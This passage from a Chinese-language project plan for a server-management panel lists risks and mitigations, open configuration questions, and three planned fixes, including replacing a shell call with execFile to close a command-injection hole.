- **演练**：一次性 VPS 上跑 SSH 加固 6 用例 + 自动回滚验证。
- **CI**：GitHub Actions，`node --check` + `npm test` + `vite build`。

---

## 8. 风险与对策

| 风险 | 影响 | 对策 |
| --- | --- | --- |
| 企业邮不给外发权限 | 邮件方案整体失效 | **已排除**（v1.0 同账号同配置可外发）；仍保留备选通道（阿里云/Resend）作为兜底 |
| SSH 加固把运维锁死 | 节点失联，需控制台介入 | 备份 + 定时自动回滚 + 面板确认（WP-3 已设计） |
| 七牛 AK/SK 泄露 | 存储被刷 | AES 加密存储 + 只回显掩码 + 最小权限子账号 + 操作审计 |
| ~~组网与 nginx 冲突~~ | ~~反代失效~~ | **已取消**（不引入组网） |
| 多系统适配摊薄精力 | 都做不好 | **已收窄**：本期只做 Linux 四类发行版 |
| 前端重构期间功能回归 | 线上不可用 | 增量迁移（新路由与旧组件并存），灰度到 HK 主控先跑 24h |

---

## 9. 待确认信息

已确认（2026-12-10）：

| # | 问题 | 答复 |
| --- | --- | --- |
| 1 | SMTP 服务商 | 腾讯企业邮免费版，v1.0 同账号实测可外发 → 域名侧无需整改 |
| 2 | 收件人 | 保留 `morzane_work@foxmail.com`、`wzhuser2021@163.com` 等 |
| 3 | 组网 | 暂无 → WP-5B 取消 |
| 4 | 七牛账号 | 用子账号；bucket 动态发现 |
| 5 | 节点规模 | 5–10 台 |
| 6 | 终端系统 | 先只做 Linux |

仍需补充（不阻塞 M0）：

1. **七牛的 bucket 命名前缀**：建议统一 `northland-`，子账号策略按前缀授权；确认后新增桶无需改代码。
2. **七牛是否有私有空间**：私有桶需要签名 URL（TTL 默认 1 小时），混合场景下要按桶区分。
3. **`.env` 实际内容**：需要在 HK 主控上确认 `SMTP_HOST / NOTIFY_EMAILS / REPORT_RECIPIENTS` 是否存在（这决定 WP-1 是"补兜底"还是"仅修解析"）。
4. **是否允许我直接改代码**：M0 的 P0-0 与邮件可立即开工，改动集中在 6 个文件内。

---

## 10. 立即可以开工的三件事（等你说开始）

1. **修 P0-0**：`agent.js` 的 `sh()` → `execFile`，白名单精确匹配（约 60 行改动，含注入回归用例）。
2. **修邮件**：`Settings.jsx` 两处正则 + 新建 `mailer.js` + `mail_log` 表 + 设置页测试发信按钮（约 200 行）。
3. **修 M0 小项**：B1（时区）、B3（offline 告警）、B4（动作超时）、B5/B6（审批权限）、B11/B12/B14（健壮性）。

以上三项互不冲突，可以一个下午连着做完。
